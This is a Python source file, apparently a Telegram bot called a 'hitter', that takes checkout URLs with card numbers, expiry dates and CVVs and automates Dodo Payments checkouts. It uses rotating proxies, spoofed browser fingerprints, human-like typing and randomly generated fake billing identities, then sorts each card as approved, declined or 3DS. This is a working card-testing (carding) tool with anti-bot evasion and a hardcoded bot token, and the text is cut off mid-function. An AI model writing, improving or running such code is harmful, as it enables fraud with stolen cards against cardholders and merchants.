#!/usr/bin/env python3
"""
Dodo Payments Telegram Hitter — FULL FIXED for Two-Step + Minimal
Hardened selectors based on real screenshots
"""

import asyncio
import base64
import json
import logging
import os
import random
import re
from concurrent.futures import ThreadPoolExecutor
from typing import Optional, Dict, Any, Tuple

from playwright.async_api import async_playwright, Page, Browser, Locator
import telebot
from telebot import apihelper
from telebot.types import Message

# ────────────────────────────────────────────────
# CONFIG
# ────────────────────────────────────────────────
BOT_TOKEN = "9113937229:AAFPW_AzD6WTp_zFtv9CJ3Lo-7MLvBVIdMA"
PROXY_DB = "proxy_pool.json"

apihelper.SESSION_TIME_TO_LIVE = 5 * 60

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s - %(levelname)s - %(message)s",
    datefmt="%H:%M:%S"
)
log = logging.getLogger("dodo")

executor = ThreadPoolExecutor(max_workers=3)

# ────────────────────────────────────────────────
# PROXY
# ────────────────────────────────────────────────
def load_proxies():
    if not os.path.exists(PROXY_DB): return []
    try:
        with open(PROXY_DB, "r") as f: return json.load(f)
    except Exception: return []

def save_proxies(proxies):
    with open(PROXY_DB, "w") as f: json.dump(proxies, f, indent=4)

def get_random_proxy():
    proxies = load_proxies()
    return random.choice(proxies) if proxies else None

def format_proxy_for_playwright(proxy_url):
    if not proxy_url: return None
    try:
        if "@" in proxy_url:
            scheme, rest = proxy_url.split("://")
            auth, server = rest.split("@")
            user, pwd = auth.split(":")
            return {"server": f"{scheme}://{server}", "username": user, "password": pwd}
        else:
            return {"server": proxy_url}
    except Exception:
        return None

# ────────────────────────────────────────────────
# IDENTITY
# ────────────────────────────────────────────────
FIRST_NAMES = ["James","Olivia","Liam","Emma","Noah","Ava","Mateo","Sofia","Lucas","Isabella","Arjun","Priya","Omar","Fatima","Hiro","Yuki","Luca","Giulia","Pierre","Chloe","Wei","Mei","Raj","Ananya","Carlos","Elena","Ethan","Mia","Benjamin","Charlotte"]
LAST_NAMES = ["Smith","Johnson","Williams","Brown","Garcia","Martinez","Lee","Kim","Patel","Sharma","Ali","Hassan","Tanaka","Sato","Rossi","Ferrari","Dubois","Laurent","Müller","Schmidt","Singh","Chen","Rodriguez","Nguyen","Wilson","Anderson","Taylor","Thomas","Moore","Jackson"]
EMAIL_DOMAINS = ["gmail.com","outlook.com","proton.me","yahoo.com","icloud.com"]

COUNTRY_NAMES = {"US":"United States","GB":"United Kingdom","CA":"Canada","DE":"Germany","FR":"France","IN":"India","AU":"Australia"}
PHONE_PREFIX = {"US":"+1","CA":"+1","GB":"+44","DE":"+49","FR":"+33","IN":"+91","AU":"+61"}

COUNTRY_DATA = {
    "US": {"name":"United States","cities":["New York","Los Angeles","Chicago","Houston","Phoenix","Philadelphia","San Antonio","San Diego","Dallas","San Jose"],"states":["NY","CA","TX","FL","IL","PA","OH","GA","NC","MI","NJ","VA","WA","AZ","MA","TN","IN","MO","MD","WI"],"postal_fmt":"us_zip"},
    "GB": {"name":"United Kingdom","cities":["London","Manchester","Birmingham","Leeds","Liverpool","Glasgow","Edinburgh","Bristol","Sheffield","Newcastle"],"states":["Greater London","Greater Manchester","West Midlands","West Yorkshire","Merseyside","Tyne and Wear","South Yorkshire"],"postal_fmt":"uk_postcode"},
    "CA": {"name":"Canada","cities":["Toronto","Vancouver","Montreal","Calgary","Ottawa","Edmonton","Winnipeg","Quebec City","Hamilton","Halifax"],"states":["ON","QC","BC","AB","MB","SK","NS","NB","NL","PE"],"postal_fmt":"ca_postal"},
    "DE": {"name":"Germany","cities":["Berlin","Munich","Hamburg","Frankfurt","Cologne","Stuttgart","Düsseldorf","Dortmund","Essen","Leipzig"],"states":["Berlin","Bayern","Hamburg","Hessen","Nordrhein-Westfalen","Baden-Württemberg","Niedersachsen","Sachsen"],"postal_fmt":"de_plz"},
    "FR": {"name":"France","cities":["Paris","Lyon","Marseille","Toulouse","Nice","Nantes","Strasbourg","Montpellier","Bordeaux","Lille"],"states":["Île-de-France","Auvergne-Rhône-Alpes","Occitanie","Nouvelle-Aquitaine","Hauts-de-France","Grand Est"],"postal_fmt":"fr_code"},
    "IN": {"name":"India","cities":["Mumbai","Delhi","Bangalore","Hyderabad","Chennai","Kolkata","Pune","Ahmedabad","Jaipur","Lucknow"],"states":["Maharashtra","Delhi","Karnataka","Telangana","Tamil Nadu","West Bengal","Gujarat","Rajasthan","Uttar Pradesh"],"postal_fmt":"in_pin"},
    "AU": {"name":"Australia","cities":["Sydney","Melbourne","Brisbane","Perth","Adelaide","Gold Coast","Canberra","Newcastle","Wollongong","Hobart"],"states":["NSW","VIC","QLD","WA","SA","TAS","ACT","NT"],"postal_fmt":"au_postcode"},
}

def generate_postal(country: str) -> str:
    fmt = COUNTRY_DATA.get(country, {}).get("postal_fmt", "us_zip")
    if fmt == "us_zip": return f"{random.randint(10000, 99999)}"
    if fmt == "uk_postcode":
        L = "ABCDEFGHJKLMNPRSTUVWXYZ"; L2 = "ABDEFGHJLNPQRSTUWXYZ"
        return f"{random.choice(L)}{random.randint(1,9)}{random.choice(L)} {random.randint(1,9)}{random.choice(L2)}{random.choice(L2)}"
    if fmt == "ca_postal":
        L = "ABCEGHJKLMNPRSTVXY"; L2 = "ABCEGHJKLMNPRSTVWXYZ"
        return f"{random.choice(L)}{random.randint(0,9)}{random.choice(L2)} {random.randint(0,9)}{random.choice(L2)}{random.randint(0,9)}"
    if fmt == "de_plz": return f"{random.randint(10000, 99999)}"
    if fmt == "fr_code": return f"{random.randint(0, 99999):05d}"
    if fmt == "in_pin": return f"{random.randint(100000, 999999)}"
    if fmt == "au_postcode": return f"{random.randint(1000, 9999)}"
    return f"{random.randint(10000, 99999)}"

def generate_phone(country: str) -> str:
    prefix = PHONE_PREFIX.get(country, "+1")
    if country in ("US","CA"): return f"{prefix}{random.randint(2000000000, 9999999999)}"
    if country == "GB": return f"{prefix}{random.randint(7000000000, 7999999999)}"
    if country == "DE": return f"{prefix}{random.randint(1500000000, 1799999999)}"
    if country == "FR": return f"{prefix}{random.randint(600000000, 799999999)}"
    if country == "IN": return f"{prefix}{random.randint(6000000000, 9999999999)}"
    if country == "AU": return f"{prefix}{random.randint(400000000, 499999999)}"
    return f"{prefix}{random.randint(2000000000, 9999999999)}"

def generate_identity(country: str = "US") -> Dict[str, str]:
    first = random.choice(FIRST_NAMES)
    last  = random.choice(LAST_NAMES)
    digits = random.randint(10, 9999)
    email = f"{first.lower()}.{last.lower()}{digits}@{random.choice(EMAIL_DOMAINS)}"
    street = f"{random.randint(1,9999)} {random.choice(['Main','Oak','Maple','Cedar','Pine','Elm','Washington','Lake','Hill','Park','River','Sunset'])} {random.choice(['St','Ave','Rd','Blvd','Ln','Dr','Way','Ct'])}"
    data = COUNTRY_DATA.get(country, COUNTRY_DATA["US"])
    return {
        "first": first, "last": last, "full_name": f"{first} {last}",
        "email": email, "street": street,
        "city": random.choice(data["cities"]),
        "state": random.choice(data["states"]),
        "postal": generate_postal(country),
        "country": country,
        "phone": generate_phone(country)
    }

# ────────────────────────────────────────────────
# PARSER
# ────────────────────────────────────────────────
def parse_message(text: str) -> Tuple[Optional[Dict], Optional[str]]:
    text = text.strip()
    url_match = re.search(r'https?://[^\s<>"\']+', text)
    if not url_match: return None, "No checkout URL found"
    url = url_match.group(0).rstrip(".,;)")
    card_match = re.search(r'\b(\d[\d \-]{11,22}\d)\b', text)
    if not card_match: return None, "No card number found"
    card = re.sub(r'\D', '', card_match.group(1))
    if not (13 <= len(card) <= 19): return None, f"Card length invalid ({len(card)})"
    rest = text.replace(card_match.group(1), " ")
    month = year = None
    exp_match = re.search(r'\b(\d{1,2})\s*[/\-\s]\s*(\d{2,4})\b', rest)
    if exp_match:
        month = exp_match.group(1).zfill(2)
        y = exp_match.group(2)
        year = y if len(y) == 4 else "20" + y
    else:
        for t in re.findall(r'\b(\d{1,4})\b', rest):
            if month is None and 1 <= int(t) <= 12: month = t.zfill(2)
            elif year is None and ((len(t)==4 and 2020<=int(t)<=2040) or (len(t)==2 and 20<=int(t)<=40)):
                year = t if len(t)==4 else "20" + t
    cvv = None
    consumed = {month, year, year[-2:] if year else None}
    for tok in re.findall(r'\b(\d{3,4})\b', rest):
        if tok not in consumed and tok != card[-4:]:
            cvv = tok
            break
    email_match = re.search(r'[\w.\-]+@[\w.\-]+\.\w+', text)
    email = email_match.group(0) if email_match else None
    if not month or not year or not cvv:
        return None, f"Missing fields — month={month} year={year} cvv={cvv}"
    return {"url":url,"card":card,"month":month,"year":year,"cvv":cvv,"email":email}, None

# ────────────────────────────────────────────────
# PLAYWRIGHT HELPERS
# ────────────────────────────────────────────────
async def human_type(locator, text: str):
    try:
        await locator.click(timeout=3000)
        await locator.fill("")
        for ch in str(text):
            await locator.type(ch, delay=random.randint(25, 50))
    except Exception:
        try:
            await locator.fill(str(text))
        except Exception:
            pass

async def find_first_visible(page: Page, selectors: list, timeout: int = 1500) -> Optional[Locator]:
    for sel in selectors:
        try:
            loc = page.locator(sel).first
            if await loc.is_visible(timeout=timeout):
                return loc
        except Exception:
            continue
    return None

async def find_first_visible_any_frame(page: Page, selectors: list, timeout: int = 1500):
    frames = [page.main_frame] + [f for f in page.frames if f != page.main_frame]
    for frame in frames:
        for sel in selectors:
            try:
                loc = frame.locator(sel).first
                if await loc.is_visible(timeout=timeout):
                    return frame, loc
            except Exception:
                continue
    return None, None

async def fill_any_frame_human(page: Page, selectors: list, value: str, timeout: int = 3500) -> bool:
    loc = await find_first_visible(page, selectors, 1000)
    if loc:
        try:
            await human_type(loc, value)
            return True
        except Exception:
            pass
    frame, loc = await find_first_visible_any_frame(page, selectors, timeout)
    if not loc:
        return False
    try:
        tag = await loc.evaluate("el => el.tagName.toLowerCase()")
        if tag == "select":
            try:
                await loc.select_option(label=value)
            except Exception:
                await loc.select_option(value=value)
        else:
            await human_type(loc, value)
        return True
    except Exception:
        return False

async def force_fill(page: Page, selectors: list, value: str, label: str, retries: int = 6) -> bool:
    """Ultra aggressive fill that works on Dodo's dynamic React form"""
    for attempt in range(retries):
        # Method 1: normal selectors on main page
        for sel in selectors:
            try:
                loc = page.locator(sel).first
                if await loc.is_visible(timeout=900):
                    await loc.scroll_into_view_if_needed()
                    await loc.click(force=True)
                    await asyncio.sleep(0.1)
                    await loc.fill("")
                    await loc.type(str(value), delay=28)
                    await asyncio.sleep(0.15)
                    # Force React state update
                    await loc.evaluate("""(el, val) => {
                        const nativeInputValueSetter = Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype, 'value').set;
                        nativeInputValueSetter.call(el, val);
                        el.dispatchEvent(new Event('input', { bubbles: true }));
                        el.dispatchEvent(new Event('change', { bubbles: true }));
                        el.dispatchEvent(new Event('blur', { bubbles: true }));
                    }""", str(value))
                    await asyncio.sleep(0.3)
                    val = await loc.input_value()
                    if val and len(val.strip()) >= 2:
                        log.info(f"{label} filled → {val[:45]}")
                        return True
            except Exception:
                continue

        # Method 2: every frame
        for frame in page.frames:
            for sel in selectors:
                try:
                    loc = frame.locator(sel).first
                    if await loc.is_visible(timeout=600):
                        await loc.click(force=True)
                        await loc.fill("")
                        await loc.type(str(value), delay=25)
                        await loc.evaluate("""(el, val) => {
                            const nativeInputValueSetter = Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype, 'value').set;
                            nativeInputValueSetter.call(el, val);
                            el.dispatchEvent(new Event('input', { bubbles: true }));
                            el.dispatchEvent(new Event('change', { bubbles: true }));
                            el.dispatchEvent(new Event('blur', { bubbles: true }));
                        }""", str(value))
                        await asyncio.sleep(0.25)
                        val = await loc.input_value()
                        if val and len(val.strip()) >= 2:
                            log.info(f"{label} filled via frame → {val[:45]}")
                            return True
                except Exception:
                    continue

        # Method 3: keyword scan on all visible text inputs
        try:
            inputs = page.locator('input[type="text"], input:not([type]), input[type="email"], input[type="tel"]')
            count = await inputs.count()
            for i in range(min(count, 18)):
                inp = inputs.nth(i)
                try:
                    if not await inp.is_visible(timeout=250):
                        continue
                    ph = (await inp.get_attribute("placeholder") or "").lower()
                    nm = (await inp.get_attribute("name") or "").lower()
                    ac = (await inp.get_attribute("autocomplete") or "").lower()
                    id_ = (await inp.get_attribute("id") or "").lower()
                    # match keywords from label
                    keys = label.lower().replace("fullname", "name").split()
                    if any(k in ph or k in nm or k in ac or k in id_ for k in keys):
                        await inp.click(force=True)
                        await inp.fill("")
                        await inp.type(str(value), delay=28)
                        await inp.evaluate("""(el, val) => {
                            const nativeInputValueSetter = Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype, 'value').set;
                            nativeInputValueSetter.call(el, val);
                            el.dispatchEvent(new Event('input', { bubbles: true }));
                            el.dispatchEvent(new Event('change', { bubbles: true }));
                            el.dispatchEvent(new Event('blur', { bubbles: true }));
                        }""", str(value))
                        await asyncio.sleep(0.25)
                        val = await inp.input_value()
                        if val and len(val.strip()) >= 2:
                            log.info(f"{label} filled via keyword scan → {val[:45]}")
                            return True
                except Exception:
                    continue
        except Exception:
            pass

        log.info(f"{label} not ready, attempt {attempt+1}/{retries}")
        await asyncio.sleep(1.0)
    log.warning(f"{label} FAILED after {retries} attempts")
    return False

async def set_country(page: Page, code: str) -> bool:
    country_sels = [
        'select[autocomplete="country"]',
        'select[name*="country" i]',
        'select[id*="country" i]',
        'button[aria-label*="country" i]',
        'div[role="combobox"]',
        '[class*="country"] select',
    ]
    loc = await find_first_visible(page, country_sels, 1800)
    if not loc:
        _, loc = await find_first_visible_any_frame(page, country_sels, 1500)
        if not loc:
            return False
    label = COUNTRY_NAMES.get(code, code)
    try:
        await loc.select_option(label=label)
        log.info(f"Country set to {label}")
        return True
    except Exception:
        pass
    try:
        await loc.select_option(value=code)
        return True
    except Exception:
        pass
    try:
        options = await loc.evaluate("el => Array.from(el.options).map(o => ({v: o.value, t: (o.textContent || '').trim()}))")
        for opt in options:
            if opt["t"].lower() == label.lower() or opt["t"].lower() == code.lower() or opt["v"].upper() == code:
                await loc.select_option(value=opt["v"])
                log.info(f"Country set via option scan → {opt['t']}")
                return True
    except Exception:
        pass
    return False

async def has_visible_error(page: Page) -> bool:
    error_sels = [
        '[role="alert"]', '[class*="error" i]', '[class*="decline" i]',
        '[class*="invalid" i]', '[class*="failed" i]',
        '[data-testid*="error" i]', '.Toastify__toast--error',
        'text="Address is required"', 'text="Payment Failed"', 'text="Your card was declined"',
        'text="Looks like something went wrong"'
    ]
    for frame in page.frames:
        for sel in error_sels:
            try:
                loc = frame.locator(sel).first
                if await loc.is_visible(timeout=300):
                    return True
            except Exception:
                continue
    return False

async def close_overlays(page: Page):
    try:
        for _ in range(3):
            await page.keyboard.press("Escape")
            await asyncio.sleep(0.08)
    except Exception:
        pass
    await asyncio.sleep(0.15)

async def dump_inputs(page: Page, prefix: str = ""):
    """Debug helper – logs every visible input so we can lock selectors"""
    try:
        log.info(f"=== INPUT DUMP {prefix} ===")
        inputs = page.locator("input, select, textarea")
        count = await inputs.count()
        log.info(f"Total form elements: {count}")
        for i in range(min(count, 20)):
            el = inputs.nth(i)
            try:
                if not await el.is_visible(timeout=200):
                    continue
                tag = await el.evaluate("e => e.tagName.toLowerCase()")
                tp = await el.get_attribute("type") or ""
                nm = await el.get_attribute("name") or ""
                ph = await el.get_attribute("placeholder") or ""
                ac = await el.get_attribute("autocomplete") or ""
                id_ = await el.get_attribute("id") or ""
                log.info(f"  [{i}] <{tag}> type={tp} name='{nm}' id='{id_}' placeholder='{ph}' autocomplete='{ac}'")
            except Exception:
                continue
        log.info("=== END DUMP ===")
    except Exception as e:
        log.warning(f"dump failed: {e}")

# ────────────────────────────────────────────────
# MODE DETECTION
# ────────────────────────────────────────────────
async def detect_mode(page: Page) -> str:
    # Two-step has "Continue to Payment" or full "Billing address" block with Address Line
    cont = await find_first_visible(page, [
        'button:has-text("Continue to Payment")',
        'button:has-text("Continue")',
        'text="Billing address"',
        'text="Address Line"',
        'input[placeholder="Address Line"]',
    ], 1500)

    # Minimal has card fields already visible + "Pay now"
    card_visible = await find_first_visible(page, [
        'input[autocomplete="cc-number"]',
        'input[placeholder*="card number" i]',
        'text="Card information"',
        'button:has-text("Pay now")',
        'button:has-text("Pay Now")',
        'text="Card"',
    ], 1200)

    if cont and not card_visible:
        return "two_step"
    if card_visible:
        return "minimal"
    # fallback
    if cont:
        return "two_step"
    return "minimal"

# ────────────────────────────────────────────────
# FILL TWO-STEP
# ────────────────────────────────────────────────
async def fill_two_step(page: Page, identity: Dict[str, str]):
    log.info("Filling TWO-STEP form...")

    await dump_inputs(page, "before two-step fill")

    # Full Name – very broad list based on real Dodo form
    await force_fill(page, [
        'input[name="fullName"]',
        'input[autocomplete="name"]',
        'input[placeholder*="Full Name" i]',
        'input[placeholder*="Name" i]',
        'input[name*="name" i]:not([name*="card"]):not([name*="user"]):not([name*="company"])',
        'input[id*="name" i]',
        'input[aria-label*="name" i]',
        'input[aria-label*="Full" i]',
        'input[type="text"]',
    ], identity["full_name"], "FullName", retries=7)

    # Email
    await force_fill(page, [
        'input[name="email"]',
        'input[type="email"]',
        'input[autocomplete="email"]',
        'input[placeholder*="email" i]',
        'input[placeholder*="john.doe" i]',
        'input[id*="email" i]',
    ], identity["email"], "Email", retries=6)

    # Phone (optional)
    await force_fill(page, [
        'input[type="tel"]',
        'input[autocomplete="tel"]',
        'input[name*="phone" i]',
        'input[placeholder*="+1" i]',
        'input[placeholder*="Phone" i]',
    ], identity.get("phone", ""), "Phone", retries=3)

    # Country
    await set_country(page, identity.get("country", "US"))
    await asyncio.sleep(1.2)

    # Address Line
    await force_fill(page, [
        'input[name="addressLine"]',
        'input[placeholder="Address Line"]',
        'input[autocomplete="address-line1"]',
        'input[placeholder*="Address" i]',
        'input[name*="address" i]',
        'input[id*="address" i]',
    ], identity["street"], "AddressLine", retries=6)

    await close_overlays(page)
    await asyncio.sleep(2.0)

    # Trigger dynamic fields
    try:
        await page.keyboard.press("Tab")
        await asyncio.sleep(0.4)
        await page.keyboard.press("Tab")
        await asyncio.sleep(0.6)
    except Exception:
        pass

    # City
    await force_fill(page, [
        'input[name="city"]',
        'input[placeholder="City"]',
        'input[autocomplete="address-level2"]',
        'input[placeholder*="City" i]',
        'input[name*="city" i]',
        'input[id*="city" i]',
    ], identity["city"], "City", retries=6)

    # State
    await force_fill(page, [
        'input[name="state"]',
        'input[placeholder="State"]',
        'input[autocomplete="address-level1"]',
        'input[placeholder*="State" i]',
        'input[name*="state" i]',
        'input[id*="state" i]',
    ], identity["state"], "State", retries=6)

    # Zip
    await force_fill(page, [
        'input[name="zipCode"]',
        'input[placeholder="Zip Code"]',
        'input[autocomplete="postal-code"]',
        'input[placeholder*="Zip" i]',
        'input[placeholder*="Postal" i]',
        'input[name*="zip" i]',
        'input[name*="postal" i]',
        'input[id*="zip" i]',
    ], identity["postal"], "Zip", retries=6)

    await close_overlays(page)
    await asyncio.sleep(0.5)

# ────────────────────────────────────────────────
# FILL MINIMAL
# ────────────────────────────────────────────────
async def fill_minimal(page: Page, identity: Dict[str, str]):
    log.info("Filling MINIMAL form...")

    await dump_inputs(page, "before minimal fill")

    # Email
    await force_fill(page, [
        'input[name="email"]',
        'input[type="email"]',
        'input[autocomplete="email"]',
        'input[placeholder*="email" i]',
        'input[id*="email" i]',
    ], identity["email"], "Email", retries=5)

    # Full name under Billing Information
    await force_fill(page, [
        'input[name="fullName"]',
        'input[autocomplete="name"]',
        'input[placeholder*="Full Name" i]',
        'input[placeholder*="Name" i]',
        'input[name*="name" i]:not([name*="card"])',
        'input[id*="name" i]',
    ], identity["full_name"], "FullName", retries=5)

    # Country
    await set_country(page, identity.get("country", "US"))
    await asyncio.sleep(0.9)

    # Zip only
    await force_fill(page, [
        'input[name="zipCode"]',
        'input[placeholder="Zip Code"]',
        'input[autocomplete="postal-code"]',
        'input[placeholder*="Zip" i]',
        'input[placeholder*="Postal" i]',
        'input[name*="zip" i]',
        'input[name*="postal" i]',
    ], identity["postal"], "Zip", retries=5)

# ────────────────────────────────────────────────
# CARD METHOD + FIELDS
# ────────────────────────────────────────────────
async def ensure_card_method_selected(page: Page) -> bool:
    quick = [
        'input[autocomplete="cc-number"]',
        'input[data-elements-stable-field-name="cardNumber"]',
        'input[placeholder*="card number" i]',
        'input[placeholder*="Card number" i]',
        'input[name*="cardnumber" i]',
    ]
    if await find_first_visible(page, quick, 800):
        return True
    _, loc = await find_first_visible_any_frame(page, quick, 800)
    if loc:
        return True

    log.info("Selecting Card method...")

    strategies = [
        'label:has-text("Card")',
        'div:has-text("Card") >> input[type="radio"]',
        'button:has-text("Card")',
        '[role="button"]:has-text("Card")',
        'div[role="button"]:has-text("Card")',
        'div:has-text("Card"):has(svg)',
        'div[class*="rounded"]:has-text("Card")',
        'text=Card >> xpath=..',
        '[data-testid*="card"]',
    ]
    for sel in strategies:
        try:
            locs = page.locator(sel)
            cnt = await locs.count()
            for i in range(min(cnt, 6)):
                loc = locs.nth(i)
                if await loc.is_visible(timeout=600):
                    box = await loc.bounding_box()
                    if box and box["width"] > 30:
                        await loc.click(force=True)
                        log.info(f"Clicked Card → {sel}")
                        await asyncio.sleep(1.8)
                        if await find_first_visible(page, quick, 1400):
                            return True
        except Exception:
            continue
    return False

async def fill_card_fields(page: Page, card: str, month: str, year: str, cvv: str) -> bool:
    log.info("Filling Card fields...")
    await asyncio.sleep(1.3)
    await ensure_card_method_selected(page)
    await asyncio.sleep(1.6)

    card_sels = [
        'input[autocomplete="cc-number"]',
        'input[data-elements-stable-field-name="cardNumber"]',
        'input[name*="cardnumber" i]',
        'input[name*="card-number" i]',
        'input[placeholder*="card number" i]',
        'input[placeholder*="Card number" i]',
        'input[placeholder*="1234" i]',
        'input[placeholder*="••••" i]',
        'input[inputmode="numeric"][maxlength="19"]',
        'input[inputmode="numeric"][maxlength="16"]',
        '#cardNumber',
        'input[id*="cardNumber" i]',
    ]

    card_ok = False
    for attempt in range(1, 10):
        if attempt in (3, 5, 7, 9):
            await ensure_card_method_selected(page)
            await asyncio.sleep(1.3)

        card_ok = await fill_any_frame_human(page, card_sels, card, timeout=3500)
        if card_ok:
            log.info(f"Card number filled on attempt {attempt}")
            break

        # deep scan
        try:
            for frame in page.frames:
                inputs = frame.locator("input")
                count = await inputs.count()
                for i in range(min(count, 30)):
                    inp = inputs.nth(i)
                    try:
                        vis = await inp.is_visible(timeout=100)
                        if not vis:
                            continue
                        ph = (await inp.get_attribute("placeholder") or "").lower()
                        nm = (await inp.get_attribute("name") or "").lower()
                        ac = (await inp.get_attribute("autocomplete") or "").lower()
                        ml = await inp.get_attribute("maxlength") or ""
                        if ("cc-number" in ac or "cardnumber" in nm or "card-number" in nm or
                            ("card" in ph and "number" in ph) or "1234" in ph or "••••" in ph or
                            ml in ("16", "19", "23")):
                            await human_type(inp, card)
                            log.info(f"Card filled via deep scan (attempt {attempt})")
                            card_ok = True
                            break
                    except Exception:
                        continue
                if card_ok:
                    break
        except Exception:
            pass

        if card_ok:
            break
        log.info(f"Card field not ready, retry {attempt}/9...")
        await asyncio.sleep(1.2)

    if not card_ok:
        await dump_inputs(page, "card field missing")
        return False

    # Expiry
    exp_value = f"{month}/{year[-2:]}"
    await fill_any_frame_human(page, [
        'input[autocomplete="cc-exp"]',
        'input[data-elements-stable-field-name="cardExpiry"]',
        'input[placeholder*="MM" i]',
        'input[placeholder*="MM / YY" i]',
        'input[placeholder*="MM/YY" i]',
        'input[name*="expir" i]',
        'input[id*="expir" i]',
    ], exp_value, timeout=3000)

    # CVC
    await fill_any_frame_human(page, [
        'input[autocomplete="cc-csc"]',
        'input[data-elements-stable-field-name="cardCvc"]',
        'input[placeholder*="CVC" i]',
        'input[placeholder*="CVV" i]',
        'input[name*="cvc" i]',
        'input[name*="cvv" i]',
        'input[id*="cvc" i]',
    ], cvv, timeout=2500)

    return True

# ────────────────────────────────────────────────
# MAIN HITTER
# ────────────────────────────────────────────────
async def hit_checkout(data: Dict[str, str]) -> Dict[str, Any]:
    url = data["url"]
    card = data["card"]
    month = data["month"]
    year = data["year"]
    cvv = data["cvv"]
    forced_email = data.get("email")

    result = {
        "status": "ERROR", "url": url, "snippet": "", "screenshot_b64": None,
        "mode": "unknown", "identity": {}, "country": "US", "error": None, "proxy": "None"
    }

    proxy_url = get_random_proxy()
    proxy_dict = format_proxy_for_playwright(proxy_url)
    if proxy_dict:
        result["proxy"] = proxy_url

    browser = None
    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(
                headless=True,
                args=["--disable-blink-features=AutomationControlled", "--no-sandbox",
                      "--disable-dev-shm-usage", "--disable-infobars", "--window-size=1280,900"]
            )
            context = await browser.new_context(
                viewport={"width": 1280, "height": 900},
                user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
                locale="en-US",
                timezone_id="America/New_York",
                proxy=proxy_dict
            )
            await context.add_init_script(
                "Object.defineProperty(navigator, 'webdriver', { get: () => undefined });"
                "Object.defineProperty(navigator, 'plugins', { get: () => [1,2,3,4,5] });"
                "Object.defineProperty(navigator, 'languages', { get: () => ['en-US','en'] });"
                "window.chrome = { runtime: {} };"
            )
            page = await context.new_page()

            log.info(f"Hitting {url} via proxy: {proxy_url if proxy_url else 'Direct'}")
            await page.goto(url, wait_until="domcontentloaded", timeout=60000)
            await asyncio.sleep(4.5)

            identity = generate_identity("US")
            if forced_email:
                identity["email"] = forced_email
            result["identity"] = identity
            log.info("Identity generated.")

            mode = await detect_mode(page)
            result["mode"] = mode
            log.info(f"Detected mode: {mode}")

            if mode == "two_step":
                await fill_two_step(page, identity)

                log.info("Clicking Continue to Payment...")
                await close_overlays(page)
                await asyncio.sleep(0.5)

                clicked = False
                for sel in [
                    'button:has-text("Continue to Payment")',
                    'button:has-text("Continue")',
                    'button#step1',
                    'button[type="submit"]:has-text("Continue")',
                ]:
                    try:
                        loc = page.locator(sel).first
                        if await loc.is_visible(timeout=2000):
                            await loc.click(force=True, timeout=8000)
                            log.info(f"Continue clicked → {sel}")
                            clicked = True
                            break
                    except Exception:
                        continue

                if clicked:
                    log.info("Waiting for payment step...")
                    await asyncio.sleep(2.8)
                    for wait_sel in [
                        'text="Card"',
                        'text="Cash App"',
                        'text="Pay now"',
                        'text="Card information"',
                        'input[autocomplete="cc-number"]',
                    ]:
                        try:
                            await page.wait_for_selector(wait_sel, timeout=7000)
                            log.info(f"Payment step ready → {wait_sel}")
                            break
                        except Exception:
                            continue
                    await asyncio.sleep(2.0)

            else:  # minimal
                await fill_minimal(page, identity)

            # Fill card (common)
            card_filled = await fill_card_fields(page, card, month, year, cvv)
            if not card_filled:
                result["error"] = "Card field not found after all retries"
                try:
                    result["screenshot_b64"] = base64.b64encode(await page.screenshot(full_page=True)).decode()
                except Exception:
                    pass
                return result

            log.info("Card details filled successfully")

            # Submit
            log.info("Submitting Payment...")
            original_url = page.url
            submit_sels = [
                'button:has-text("Pay Now")',
                'button:has-text("Pay now")',
                'button:has-text("Pay Now →")',
                'button:has-text("Pay")',
                'button[type="submit"]',
            ]
            submit_loc = await find_first_visible(page, submit_sels, 2500)
            if not submit_loc:
                _, submit_loc = await find_first_visible_any_frame(page, submit_sels, 2000)

            clicked = False
            if submit_loc:
                try:
                    async with page.expect_navigation(timeout=14000, wait_until="domcontentloaded"):
                        await submit_loc.click(force=True)
                    log.info("Pay clicked + navigation")
                    clicked = True
                except Exception:
                    pass
                if not clicked:
                    try:
                        await submit_loc.scroll_into_view_if_needed()
                        await asyncio.sleep(0.3)
                        await submit_loc.click(force=True, timeout=5000)
                        log.info("Pay force-clicked")
                        clicked = True
                    except Exception:
                        pass
                if not clicked:
                    try:
                        await submit_loc.evaluate("el => el.click()")
                        log.info("Pay JS-clicked")
                        clicked = True
                    except Exception:
                        pass

            if not clicked:
                try:
                    await page.keyboard.press("Enter")
                    log.info("Pressed Enter as last resort")
                except Exception:
                    pass

            await asyncio.sleep(3.8)

            # Result detection
            log.info("Waiting for payment result...")
            final_status = "UNKNOWN"
            final_snippet = "No clear success/decline detected"

            for i in range(20):
                await asyncio.sleep(1.5)
                current_url = page.url
                body_text = ""
                try:
                    body_text = await page.inner_text("body")
                except Exception:
                    pass
                body_lower = body_text.lower()

                if any(w in body_lower for w in [
                    "3ds", "3-d secure", "3d secure", "verify your", "authentication required",
                    "complete authentication", "challenge", "otp", "one-time password",
                    "secure code", "bank verification"
                ]):
                    final_status = "3DS"
                    final_snippet = "3DS / authentication required"
                    break

                if any(w in body_lower for w in [
                    "thank you", "payment successful", "payment complete", "order confirmed",
                    "payment received", "successfully paid", "transaction successful",
                    "payment has been processed", "your payment was successful",
                    "payment approved", "order placed", "receipt", "confirmation"
                ]):
                    final_status = "SUCCESS"
                    final_snippet = "Payment successful"
                    break

                if await has_visible_error(page) or any(w in body_lower for w in [
                    "payment failed", "your card was declined", "card was declined",
                    "status: failed", "status: × failed", "looks like something went wrong",
                    "declined", "do not honor", "insufficient funds", "invalid card",
                    "transaction failed", "unable to process", "try another card",
                    "card not supported", "expired card", "incorrect cvc", "invalid cvv",
                    "error processing payment", "please contact your bank"
                ]):
                    final_status = "DECLINED"
                    final_snippet = "Card declined / Payment Failed"
                    break

                if current_url != original_url:
                    low_url = current_url.lower()
                    if any(x in low_url for x in ["success", "thank", "complete", "confirm", "receipt"]):
                        final_status = "SUCCESS"
                        final_snippet = "Success URL detected"
                        break
                    if not any(x in low_url for x in ["checkout", "session", "payment", "pay"]):
                        final_status = "SUCCESS"
                        final_snippet = "Redirected after payment"
                        break

                try:
                    pay_visible = await page.locator('button:has-text("Pay now"), button:has-text("Pay Now"), button:has-text("Pay")').first.is_visible(timeout=400)
                except Exception:
                    pay_visible = False

                if not pay_visible and i >= 5:
